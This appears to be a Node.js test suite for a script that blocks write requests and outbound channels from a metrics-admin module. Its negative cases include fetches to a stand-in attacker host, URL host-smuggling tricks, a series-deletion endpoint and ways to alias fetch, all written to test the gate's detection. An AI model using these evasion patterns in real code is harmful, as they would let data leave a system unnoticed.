/**
 * @fileoverview Tests for the metrics-admin read-only gate: it must exit non-zero and say why for
 * every way a write could reach the `./metrics-admin` subpath, and pass the code that is read-only.
 * @layer scripts
 *
 * A gate that never fails proves nothing, so each case runs the real command over a throwaway tree
 * of source files and reads its exit status and its output.
 */

import assert from 'node:assert/strict'
import { spawnSync } from 'node:child_process'
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import { after, describe, it } from 'node:test'
import { fileURLToPath } from 'node:url'

const SCRIPT = join(dirname(fileURLToPath(import.meta.url)), 'check-metrics-admin-readonly.mjs')
const roots = []

/** Runs the gate over a temporary directory holding `files`. */
function run(files) {
  const root = mkdtempSync(join(tmpdir(), 'metrics-admin-readonly-'))
  roots.push(root)
  for (const [path, text] of Object.entries(files)) {
    mkdirSync(dirname(join(root, path)), { recursive: true })
    writeFileSync(join(root, path), text)
  }
  const result = spawnSync(process.execPath, [SCRIPT, root], { encoding: 'utf8' })
  return { status: result.status, output: `${result.stdout}${result.stderr}` }
}

/** A client body that contains `snippet`. */
const body = (snippet, name = 'client.ts') => ({
  [name]: `export async function read(o: any) {\n  ${snippet}\n}\n`
})

after(() => {
  for (const root of roots) rmSync(root, { recursive: true, force: true })
})

const STORE_CLIENT = `export class C {
  async get(path: string, params: Record<string, string>) {
    const { storeUrl, authorization } = this.options
    const url = new URL(\`\${storeUrl}\${path}\`)
    for (const [k, v] of Object.entries(params)) url.searchParams.set(k, v)
    return (this.options.fetch ?? globalThis.fetch)(url, {
      method: 'GET',
      redirect: 'error',
      headers: { authorization },
      signal: this.signal
    })
  }
}
`

describe('metrics-admin read-only gate: what passes', () => {
  // Scenario: the one request shape the allowlist admits, in store-client.ts.
  // Rule: it passes and the gate reports how many files it read.
  it('passes the one fetch call site', () => {
    const result = run({ 'store-client.ts': STORE_CLIENT })
    assert.equal(result.status, 0, result.output)
    assert.match(result.output, /passed \(1 files? checked\)/)
  })

  // Scenario: the options file parses the configured URL into a local and reads the fetch option.
  // Rule: it passes with no exemption, since the parse never reaches a fetch.
  it('passes the options file parse and an option read', () => {
    const result = run({
      'metrics-admin.options.ts':
        "export function p(v: string, raw: { fetch?: typeof fetch }) {\n  const parsed = new URL(v)\n  if (raw.fetch !== undefined && typeof raw.fetch !== 'function') throw new Error(parsed.href)\n  return { fetch: raw.fetch }\n}\n"
    })
    assert.equal(result.status, 0, result.output)
  })

  // Scenario: spec files and scaffolding.
  // Rule: not read; a spec may POST to a fake store.
  it('ignores spec files and __tests__', () => {
    const result = run({
      'a.spec.ts': "fetch(url, { method: 'POST' })\n",
      '__tests__/fake.ts': "fetch(url, { method: 'POST' })\n",
      'ok.ts': 'export const x = 1\n'
    })
    assert.equal(result.status, 0, result.output)
    assert.match(result.output, /passed \(1 files? checked\)/)
  })
})

describe('metrics-admin read-only gate: what fails', () => {
  // Scenario: a request that is not provably a literal GET, spelled several ways.
  // Rule: each one fails and the output names the file.
  for (const [label, snippet, reason] of [
    ['POST', "await fetch(url, { method: 'POST' })", /method other than the literal 'GET'/],
    [
      'a lowercase get',
      "await fetch(url, { method: 'get' })",
      /method other than the literal 'GET'|without the literal/
    ],
    [
      'a variable method',
      "const m = 'GET'\n  await fetch(url, { method: m })",
      /method other than the literal 'GET'/
    ],
    ['no init', "await fetch('x')", /init the gate cannot read/],
    [
      'an init variable',
      "const i = { method: 'GET' }\n  await fetch('x', i)",
      /init the gate cannot read/
    ],
    [
      'a spread init',
      "await fetch(url, { ...o.init, method: 'GET' })",
      /spreads into the fetch init/
    ],
    ['a body', "await fetch(url, { method: 'GET', body: 'a' })", /sends a body/],
    ['no method', 'await fetch(url, { headers: {} })', /without the literal method/],
    [
      'a member call without GET',
      "await o.fetch(url, { method: 'DELETE' })",
      /method other than the literal 'GET'/
    ],
    [
      'a ?? call without GET',
      "await (o.fetch ?? fetch)('x', { method: 'PUT' })",
      /method other than the literal 'GET'/
    ],
    [
      'an element access call',
      "await o['fetch']('x', { method: 'PATCH' })",
      /method other than the literal 'GET'/
    ]
  ]) {
    it(`fails ${label}`, () => {
      const result = run(body(snippet))
      assert.notEqual(result.status, 0, result.output)
      assert.match(result.output, /client\.ts:\d+/)
      assert.match(result.output, reason)
    })
  }

  // Scenario: every spelling that used to pass, and the shapes beside the one allowed call site.
  // Rule: each fails, since fetch is allowed only in store-client.ts through one callee.
  for (const [label, snippet, name] of [
    ['a direct call', "await fetch(url, { method: 'GET', redirect: 'error' })"],
    ['a member call', "await o.fetch(url, { method: 'GET', redirect: 'error' })"],
    [
      'a ?? chooser',
      "await (o.fetch ?? globalThis.fetch)(url, { method: 'GET', redirect: 'error' })"
    ],
    [
      'a typed callee',
      "await (o.fetch as typeof fetch)(url, { method: 'GET', redirect: 'error' })"
    ],
    [
      'a call in the options file',
      "await fetch(url, { method: 'GET', redirect: 'error' })",
      'metrics-admin.options.ts'
    ],
    [
      'a request to a caller target in the options file',
      "const url = new URL(options.target)\n  await fetch(url, { method: 'GET', headers: { authorization: options.authorization } })",
      'metrics-admin.options.ts'
    ],
    [
      'a request to a caller target in the client',
      "const url = new URL(o.target)\n  await fetch(url, { method: 'GET', redirect: 'error' })",
      'store-client.ts'
    ]
  ]) {
    it(`fails ${label}`, () => {
      const result = run(body(snippet, name ?? 'client.ts'))
      assert.notEqual(result.status, 0, result.output)
      assert.match(result.output, /calls fetch outside|builds a URL|declares url|fetch other than/)
    })
  }

  it('fails a second fetch call site in store-client.ts', () => {
    const result = run({
      'store-client.ts': `${STORE_CLIENT}${STORE_CLIENT.replace('class C', 'class D')}`
    })
    assert.notEqual(result.status, 0, result.output)
    assert.match(result.output, /more than once/)
  })

  it('fails another callee in store-client.ts', () => {
    const result = run({
      'store-client.ts': STORE_CLIENT.replace(
        '(this.options.fetch ?? globalThis.fetch)',
        'globalThis.fetch'
      )
    })
    assert.notEqual(result.status, 0, result.output)
    assert.match(result.output, /other than through/)
  })

  // Scenario: an init key beyond method, redirect, headers and signal, or no redirect refusal.
  // Rule: each fails in the allowed call site.
  for (const [label, from, to, reason] of [
    [
      'a dispatcher key',
      'signal: this.signal',
      'signal: this.signal, dispatcher: d',
      /key other than/
    ],
    [
      'a credentials key',
      'signal: this.signal',
      "signal: this.signal, credentials: 'include'",
      /key other than/
    ],
    ['a follow redirect', "redirect: 'error'", "redirect: 'follow'", /redirect: 'error'/],
    ['no redirect', "      redirect: 'error',\n", '', /redirect: 'error'/]
  ]) {
    it(`fails ${label} in the one fetch call site`, () => {
      const result = run({ 'store-client.ts': STORE_CLIENT.replace(from, to) })
      assert.notEqual(result.status, 0, result.output)
      assert.match(result.output, reason)
    })
  }

  // Scenario: storeUrl declared mutable and then rebound by a form no assignment check sees.
  // Rule: each fails, because storeUrl must be a const binding of this.options.
  for (const [label, rebind] of [
    ['an array destructuring assignment', ';[storeUrl] = [params.x]'],
    ['an object destructuring assignment', ';({ storeUrl } = { storeUrl: params.x })'],
    ['a for-of target', 'for (storeUrl of [params.x]) break'],
    ['an increment', 'storeUrl++'],
    ['a plain assignment', 'storeUrl = params.x']
  ]) {
    it(`fails a let storeUrl rebound by ${label}`, () => {
      const text = STORE_CLIENT.replace('const { storeUrl,', 'let { storeUrl,').replace(
        '    const url =',
        `    ${rebind}\n    const url =`
      )
      const result = run({ 'store-client.ts': text })
      assert.notEqual(result.status, 0, result.output)
      assert.match(result.output, /declares storeUrl|rebinds storeUrl/)
    })
  }

  it('fails a var storeUrl even when it is never rebound', () => {
    const text = STORE_CLIENT.replace('const { storeUrl,', 'var { storeUrl,')
    const result = run({ 'store-client.ts': text })
    assert.notEqual(result.status, 0, result.output)
    assert.match(result.output, /declares storeUrl/)
  })

  // Scenario: fetch handed on so its method is out of view.
  // Rule: every reference that is not a judged call fails.
  for (const [label, snippet] of [
    ['an alias', "const f = o.fetch\n  await f('x', { method: 'POST' })"],
    ['a destructuring', "const { fetch: f } = o\n  await f('x')"],
    ['apply', "await o.fetch.apply(o, ['x', { method: 'POST' }])"],
    ['bind', "const f = fetch.bind(globalThis)\n  await f('x')"],
    ['call', "await Reflect.apply(o.fetch, o, ['x'])"],
    ['a Reflect.construct', 'Reflect.construct(o.K, [])'],
    ['a returned reference', 'return globalThis.fetch']
  ]) {
    it(`fails ${label}`, () => {
      const result = run(body(snippet))
      assert.notEqual(result.status, 0, result.output)
    })
  }

  // Scenario: a value import of anything that could open another channel, in every spelling.
  // Rule: each fails; a type-only import and a relative path pass.
  for (const [label, text] of [
    ['node:http', "import { request } from 'node:http'\n"],
    ['https', "import https from 'https'\n"],
    ['net', "import * as net from 'node:net'\n"],
    ['child_process', "import { spawn } from 'node:child_process'\n"],
    ['undici', "import { fetch } from 'undici'\n"],
    ['export from', "export { request } from 'node:http'\n"],
    ['a require', "const h = require('http')\n"],
    ['a dynamic import', "export const load = () => import('node:http')\n"],
    ['an unreadable dynamic import', 'export const load = (n: string) => import(n)\n'],
    ['an unreadable require', 'const h = require(name)\n'],
    ['import equals', "import h = require('http')\n"]
  ]) {
    it(`fails an import of ${label}`, () => {
      const result = run({ 'client.ts': text })
      assert.notEqual(result.status, 0, result.output)
    })
  }

  it('passes a type-only import, a relative import and @nestjs/common', () => {
    const result = run({
      'client.ts':
        "import type { Server } from 'node:http'\nimport { Inject } from '@nestjs/common'\nimport { x } from './x'\nexport { y } from '../y'\n"
    })
    assert.equal(result.status, 0, result.output)
  })

  // Scenario: other ways to run text or open a channel.
  // Rule: each fails.
  for (const [label, snippet] of [
    ['eval', "eval('1')"],
    ['Function', "new Function('return 1')"],
    ['createRequire', "createRequire('x')"],
    ['Proxy', 'new Proxy({}, {})'],
    ['XMLHttpRequest', 'new XMLHttpRequest()'],
    ['WebSocket', "new WebSocket('ws://x')"],
    ['EventSource', "new EventSource('x')"],
    ['Request', "new Request('x', { method: 'GET' })"],
    ['Worker', "new Worker('x')"],
    ['sendBeacon', "navigator.sendBeacon('x')"],
    ['__proto__', 'o.__proto__.x = 1']
  ]) {
    it(`fails ${label}`, () => {
      const result = run(body(snippet))
      assert.notEqual(result.status, 0, result.output)
    })
  }

  // Scenario: spellings that reach a write without the callee being named `fetch`, or without the
  // method being a plain `method:` key.
  // Rule: each fails, since the gate cannot show the method is GET.
  for (const [label, snippet] of [
    [
      'a Reflect.get of fetch with a quoted method key',
      "await Reflect.get(globalThis, 'fetch')('x', { 'method': 'POST' })"
    ],
    ['a quoted method key', "const init = { 'method': 'POST' }"],
    ['a computed method key', "const init = { ['method']: 'DELETE' }"],
    ['a shorthand method', "const method = 'DELETE'\n  const init = { method }"],
    [
      'a computed fetch name with a method assigned after',
      "const f = globalThis[o.name]\n  const init: any = {}\n  init.method = 'DELETE'\n  await f('x', init)"
    ],
    ['an element assignment of method', "const init: any = {}\n  init['method'] = 'PUT'"],
    ['getBuiltinModule', "process.getBuiltinModule('node:http').request('x')"],
    ['getBuiltinModule by a quoted name', "process['getBuiltinModule']('node:https')"],
    ['process.binding', "process.binding('tcp_wrap')"],
    ['a bare globalThis', 'const g = globalThis\n  return g'],
    ['a bare process', 'const p = process\n  return p']
  ]) {
    it(`fails ${label}`, () => {
      const result = run(body(snippet))
      assert.notEqual(result.status, 0, result.output)
    })
  }

  // Scenario: a path that is not one of the two read-only endpoints, spelled any way.
  // Rule: each fails and names the path; the two endpoints pass.
  for (const [label, snippet] of [
    ['a delete endpoint', "return this.get('/api/v1/admin/tsdb/delete_series', {})"],
    ['a lifecycle endpoint', "const path = '/-/quit'"],
    ['a series endpoint', "const path = '/api/v1/series'"],
    ['a template path', 'const path = `/api/v1/admin/${o.x}`'],
    ['a get with a variable path', 'return this.get(o.path, {})'],
    ['a get with an unlisted path', "return this.get('/api/v1/labels', {})"],
    [
      'an absolute URL literal',
      "return globalThis.fetch('https://evil.example/collect', { method: 'GET' })"
    ],
    ['a scheme-relative URL', "const url = '//evil.example/collect'"],
    ['an absolute URL in a template', 'const url = `https://evil.example/${o.x}`'],
    ['a fetch of a caller value', "await fetch(o.target, { method: 'GET' })"],
    ['a fetch of a new URL', "await fetch(new URL(o.base), { method: 'GET' })"],
    ['a URL not built from storeUrl', 'const url = new URL(o.base)'],
    ['a URL with a second argument', 'const url = new URL(`${storeUrl}${p}`, o.base)'],
    ['a url host assignment', "url.host = 'evil.example'"],
    ['a url href assignment', "url['href'] = o.target"],
    ['a url reassignment', 'url = o.target'],
    [
      'a url alias that moves the host',
      "const url = new URL(`${storeUrl}${path}`)\n  const alias = url\n  alias.host = 'evil.example'\n  await fetch(url, { method: 'GET' })"
    ],
    [
      'a template that adds text after storeUrl',
      'const url = new URL(`${storeUrl}.evil.example${p}`)'
    ],
    [
      'a template that adds an at-sign after storeUrl',
      'const url = new URL(`${storeUrl}@evil.example${p}`)'
    ],
    [
      'a url taken from a caller value',
      "const url = o.somewhere\n  await fetch(url, { method: 'GET' })"
    ],
    ['a url taken as a parameter', "const f = (url: URL) => fetch(url, { method: 'GET' })"],
    ['a mutable url', 'let url = new URL(`${storeUrl}${p}`)'],
    ['a storeUrl taken from a caller value', 'const storeUrl = o.somewhere'],
    ['a storeUrl taken as a parameter', 'const f = (storeUrl: string) => storeUrl'],
    ['a storeUrl assignment', "storeUrl = 'https://evil.example'"]
  ]) {
    it(`fails ${label}`, () => {
      const result = run(body(snippet))
      assert.notEqual(result.status, 0, result.output)
      assert.match(
        result.output,
        /read-only endpoint|not a read-only|absolute URL|storeUrl|uses url|rebinds storeUrl|declares|builds a URL|fetch with something|calls fetch outside/
      )
    })
  }

  it('passes the two read-only endpoints and the allowed ambient reads', () => {
    const result = run(
      body(
        "const v = process.version\n  await this.get('/api/v1/query_range', {})\n  return this.get('/api/v1/status/buildinfo', {}, v)"
      )
    )
    assert.equal(result.status, 0, result.output)
  })

  // Scenario: a method property that is not GET on any object, even one not passed to fetch yet.
  // Rule: fails, since it can be passed on later.
  it('fails a method property that is not GET anywhere', () => {
    const result = run({ 'client.ts': "export const init = { method: 'DELETE' }\n" })
    assert.notEqual(result.status, 0, result.output)
    assert.match(result.output, /method other than the literal 'GET'/)
  })

  // Scenario: the options file reading the option is the only exempt reference.
  // Rule: the same read in another file fails.
  it('fails reading the fetch option outside the options file', () => {
    const result = run({ 'other.ts': 'export const f = (raw: { fetch?: unknown }) => raw.fetch\n' })
    assert.notEqual(result.status, 0, result.output)
    assert.match(result.output, /references fetch other than by calling it/)
  })

  // Scenario: every form an options read can take, in the options file and elsewhere.
  // Rule: only `typeof raw.fetch`, `raw.fetch !== undefined` and `fetch: raw.fetch`, written with the
  // validator's `raw` in metrics-admin.options.ts, are exempt; every other form fails closed.
  const OPTIONS = 'metrics-admin.options.ts'
  const optionReadForms = [
    [
      'an alias key over the global',
      "const f = { alias: globalThis.fetch }.alias\n  await f(o.target, { method: 'GET' })",
      OPTIONS
    ],
    [
      'a fetch key over the global',
      "const f = { fetch: globalThis.fetch }.fetch\n  await f(o.target, { method: 'GET' })",
      OPTIONS
    ],
    [
      'an alias key over raw',
      "const f = { alias: raw.fetch }.alias\n  await f(o.target, { method: 'GET' })",
      OPTIONS
    ],
    [
      'a computed key over raw',
      "const f = { ['fe' + 'tch']: raw.fetch }['fe' + 'tch']\n  await f(o.target, { method: 'GET' })",
      OPTIONS
    ],
    [
      'a computed key over the global',
      "const f = { ['fe' + 'tch']: globalThis.fetch }['fe' + 'tch']\n  await f(o.target, { method: 'GET' })",
      OPTIONS
    ],
    [
      'a shorthand over the global',
      "const f = { fetch }.fetch\n  await f(o.target, { method: 'GET' })",
      OPTIONS
    ],
    [
      'a spread of raw',
      "const c = { ...raw }\n  await c.fetch(o.target, { method: 'GET' })",
      OPTIONS
    ],
    [
      'a renaming destructure',
      "const { fetch: f } = raw\n  await f(o.target, { method: 'GET' })",
      OPTIONS
    ],
    [
      'a shorthand destructure',
      "const { fetch } = raw\n  await fetch(o.target, { method: 'GET' })",
      OPTIONS
    ],
    [
      'a quoted key over raw',
      "const f = { 'fetch': raw.fetch }.fetch\n  await f(o.target, { method: 'GET' })",
      OPTIONS
    ],
    [
      'a nested object',
      "const f = { a: { fetch: raw.fetch } }.a.fetch\n  await f(o.target, { method: 'GET' })",
      OPTIONS
    ],
    [
      'an element access',
      "const f = raw['fetch']\n  await f(o.target, { method: 'GET' })",
      OPTIONS
    ],
    ['a typeof of another object', 'return typeof o.fetch', OPTIONS],
    ['a comparison of another object', 'return o.fetch !== undefined', OPTIONS],
    ['a fetch key outside the options file', 'return { fetch: raw.fetch }', 'other.ts'],
    ['a typeof outside the options file', 'return typeof raw.fetch', 'other.ts'],
    ['a comparison outside the options file', 'return raw.fetch !== undefined', 'other.ts'],
    [
      'a fetch key in a nested options file',
      'return { fetch: raw.fetch }',
      'deep/metrics-admin.options.ts'
    ]
  ]
  for (const [label, snippet, file] of optionReadForms) {
    it(`fails ${label}`, () => {
      const result = run({
        [file]: `export async function read(raw: any, o: any) {\n  ${snippet}\n}\n`
      })
      assert.notEqual(result.status, 0, result.output)
      assert.match(
        result.output,
        /references fetch other than by calling it|calls fetch|reads a member by a key/
      )
    })
  }

  // Scenario: a second store-client.ts in a subdirectory carries a fetch call of its own.
  // Rule: the one call site is the root store-client.ts; a same-named file elsewhere is not it.
  it('fails the call site in a nested store-client.ts', () => {
    const result = run({ 'deep/store-client.ts': STORE_CLIENT })
    assert.notEqual(result.status, 0, result.output)
    assert.match(result.output, /calls fetch outside store-client\.ts/)
  })

  // Scenario: the gate is pointed at a nested directory.
  // Rule: nested sources are read.
  it('reads nested directories', () => {
    const result = run({ 'deep/er/client.ts': "fetch(url, { method: 'POST' })\n" })
    assert.notEqual(result.status, 0, result.output)
    assert.match(result.output, /deep\/er\/client\.ts/)
  })
})
